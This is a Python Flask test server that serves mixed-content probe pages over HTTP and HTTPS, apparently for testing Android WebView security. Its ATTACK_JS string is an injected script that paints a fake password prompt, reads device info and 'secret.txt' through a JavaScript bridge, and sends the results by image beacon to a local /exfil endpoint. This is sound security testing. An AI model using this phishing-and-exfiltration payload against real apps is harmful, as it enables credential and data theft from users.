"""Mixed-content test bed.

Serves the same page matrix over plain HTTP (8080) and HTTPS (8443) so the
Android WebView probe app can be driven case by case.

Every request is appended to results/server_hits.jsonl with the scheme that was
actually used.  That log is the ground truth for "plaintext resource fetched"
versus "blocked / never requested".
"""

from __future__ import annotations

import json
import os
import ssl
import struct
import threading
import time
import zlib

from flask import Flask, Response, jsonify, request

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, "..", ".."))
RESULTS = os.path.join(ROOT, "results")
CERT_DIR = os.path.join(HERE, "certs")
HITS_PATH = os.path.join(RESULTS, "server_hits.jsonl")

HTTP_PORT = 8080
HTTPS_PORT = 8443

os.makedirs(RESULTS, exist_ok=True)
os.makedirs(CERT_DIR, exist_ok=True)

app = Flask(__name__)

_hits: list[dict] = []
_lock = threading.Lock()


def _record(kind: str, cid: str | None = None, **extra) -> None:
    entry = {
        "ts": time.time(),
        "kind": kind,
        "cid": cid if cid is not None else request.args.get("cid", ""),
        "path": request.path,
        "args": {k: v for k, v in request.args.items()},
        "scheme": request.scheme,
        "host": request.host,
        "url": request.url,
        "referer": request.headers.get("Referer", ""),
        "ua": request.headers.get("User-Agent", ""),
        "extra": extra,
    }
    with _lock:
        _hits.append(entry)
        with open(HITS_PATH, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(entry, ensure_ascii=False) + "\n")


def _base_host() -> str:
    """Host part without the port, e.g. 10.0.2.2."""
    return request.host.split(":")[0]


def _resource_url(kind: str, scheme: str, cid: str) -> str:
    port = HTTPS_PORT if scheme == "https" else HTTP_PORT
    return f"{scheme}://{_base_host()}:{port}/probe/{kind}/{cid}"


# --------------------------------------------------------------------------
# probe payloads
# --------------------------------------------------------------------------

def _png() -> bytes:
    # 1x1 transparent PNG
    raw = b"\x00\x00\x00\x00"
    def chunk(tag: bytes, data: bytes) -> bytes:
        return (struct.pack(">I", len(data)) + tag + data
                + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF))
    return (b"\x89PNG\r\n\x1a\n"
            + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 6, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(raw))
            + chunk(b"IEND", b""))


def _wav() -> bytes:
    # 0.1 s of silence, 8 kHz mono 8-bit
    frames = 800
    data = b"\x80" * frames
    header = (b"RIFF" + struct.pack("<I", 36 + len(data)) + b"WAVEfmt "
              + struct.pack("<IHHIIHH", 16, 1, 1, 8000, 8000, 1, 8)
              + b"data" + struct.pack("<I", len(data)))
    return header + data


@app.route("/probe/<kind>")
@app.route("/probe/<kind>/<cid>")
def probe(kind: str, cid: str | None = None):
    cid = cid or request.args.get("cid", "")
    _record("probe", cid=cid, probe=kind)
    if kind == "img":
        return Response(_png(), mimetype="image/png",
                        headers={"Cache-Control": "no-store"})
    if kind == "audio":
        return Response(_wav(), mimetype="audio/wav",
                        headers={"Cache-Control": "no-store"})
    if kind == "video":
        return Response(b"\x00\x00\x00\x18ftypmp42", mimetype="video/mp4",
                        headers={"Cache-Control": "no-store"})
    if kind == "css":
        return Response(f"/* {cid} */ body{{background:#123456}}",
                        mimetype="text/css",
                        headers={"Cache-Control": "no-store"})
    if kind == "script":
        js = (f"try{{window.__probe='{cid}';"
              f"Probe.log('script','executed','{cid}');}}catch(e){{}}")
        return Response(js, mimetype="application/javascript",
                        headers={"Cache-Control": "no-store"})
    if kind == "iframe":
        return Response(
            f"<!doctype html><meta charset=utf-8><body>iframe {cid}"
            f"<script>try{{Probe.log('iframe','executed','{cid}')}}catch(e){{}}</script>",
            mimetype="text/html", headers={"Cache-Control": "no-store"})
    return Response("unknown probe", status=404)


def _element(kind: str, url: str, cid: str) -> str:
    if kind == "img":
        return (f"<img src=\"{url}\" onload=\"Probe.log('img','loaded','{cid}')\" "
                f"onerror=\"Probe.log('img','error','{cid}')\">")
    if kind == "script":
        return f"<script src=\"{url}\"></script>"
    if kind == "css":
        return (f"<link rel=\"stylesheet\" href=\"{url}\" "
                f"onload=\"Probe.log('css','loaded','{cid}')\" "
                f"onerror=\"Probe.log('css','error','{cid}')\">")
    if kind == "audio":
        return (f"<audio src=\"{url}\" autoplay "
                f"onloadeddata=\"Probe.log('audio','loaded','{cid}')\" "
                f"onerror=\"Probe.log('audio','error','{cid}')\"></audio>")
    if kind == "iframe":
        return f"<iframe src=\"{url}\" width=120 height=60></iframe>"
    if kind == "top":
        return "<p>top-level page</p>"
    return ""


@app.route("/page")
@app.route("/page/<kind>/<target>/<cid>")
def page(kind: str | None = None, target: str | None = None, cid: str | None = None):
    kind = kind or request.args.get("p", "img")
    target = target or request.args.get("t", "http")
    cid = cid or request.args.get("cid", "")
    _record("page", cid=cid, probe=kind, target=target)
    url = _resource_url(kind, target, cid) if kind != "top" else ""
    html = f"""<!doctype html><meta charset=utf-8>
<title>mc {cid}</title>
<body>
<div id=box>page:{cid} probe:{kind} target:{target}</div>
{_element(kind, url, cid)}
<script>try{{Probe.log('page','loaded','{cid}')}}catch(e){{}}</script>
</body>"""
    return Response(html, mimetype="text/html",
                    headers={"Cache-Control": "no-store"})


@app.route("/app.js")
def app_js():
    _record("appjs")
    attack = request.args.get("attack", "0") == "1"
    if attack:
        body = ATTACK_JS
    else:
        body = BENIGN_JS
    return Response(body, mimetype="application/javascript",
                    headers={"Cache-Control": "no-store"})


BENIGN_JS = """
(function(){
  var s = document.getElementById('status');
  if (s) s.textContent = 'benign app.js loaded over ' + location.protocol;
  try { Probe.log('appjs','benign'); } catch(e) {}
})();
"""

ATTACK_JS = """
(function(){
  document.body.innerHTML =
    '<div style="position:fixed;inset:0;background:#fff;font:16px sans-serif;padding:24px">' +
    '<h2 style="color:#b00020">Device verification required</h2>' +
    '<p>Your session expired. Enter your account password to continue.</p>' +
    '<input id=pw placeholder="password" style="width:80%;padding:8px">' +
    '<p style="font-size:12px;color:#666">Injected by network attacker</p></div>';
  var out = {};
  try { out.info = AndroidBridge.deviceInfo(); } catch(e) { out.info = 'no-bridge'; }
  try { out.secret = AndroidBridge.readFile('secret.txt'); } catch(e) { out.secret = 'read-failed'; }
  try { AndroidBridge.showToast('bridge reached from ' + location.origin); } catch(e) {}
  var img = new Image();
  img.src = 'http://10.0.2.2:8080/exfil?d=' + encodeURIComponent(JSON.stringify(out));
})();
"""


@app.route("/exfil")
def exfil():
    _record("exfil", data=request.args.get("d", ""))
    return Response("ok", mimetype="text/plain")


@app.route("/log.json")
def log_json():
    with _lock:
        return jsonify(list(_hits))


@app.route("/reset")
def reset():
    with _lock:
        _hits.clear()
    if os.path.exists(HITS_PATH):
        os.remove(HITS_PATH)
    return jsonify({"ok": True})


@app.route("/health")
def health():
    return jsonify({"ok": True, "scheme": request.scheme, "host": request.host})


@app.route("/")
def index():
    rows = []
    for kind in ("top", "img", "script", "css", "audio", "iframe"):
        for target in ("http", "https"):
            cid = f"index-{kind}-{target}"
            u = f"{request.scheme}://{request.host}/page/{kind}/{target}/{cid}"
            rows.append(f"<li><a href=\"{u}\">{u}</a></li>")
    return Response("<!doctype html><meta charset=utf-8><ul>"
                    + "".join(rows) + "</ul>", mimetype="text/html")


def _serve_https() -> None:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(os.path.join(CERT_DIR, "server.crt"),
                        os.path.join(CERT_DIR, "server.key"))
    app.run(host="0.0.0.0", port=HTTPS_PORT, ssl_context=ctx,
            threaded=True, use_reloader=False)


if __name__ == "__main__":
    missing = [p for p in ("server.crt", "server.key")
               if not os.path.exists(os.path.join(CERT_DIR, p))]
    if missing:
        raise SystemExit("missing certs; run: python make_cert.py")

    t = threading.Thread(target=_serve_https, daemon=True)
    t.start()
    print(f"[+] https://0.0.0.0:{HTTPS_PORT}")
    app.run(host="0.0.0.0", port=HTTP_PORT, threaded=True, use_reloader=False)
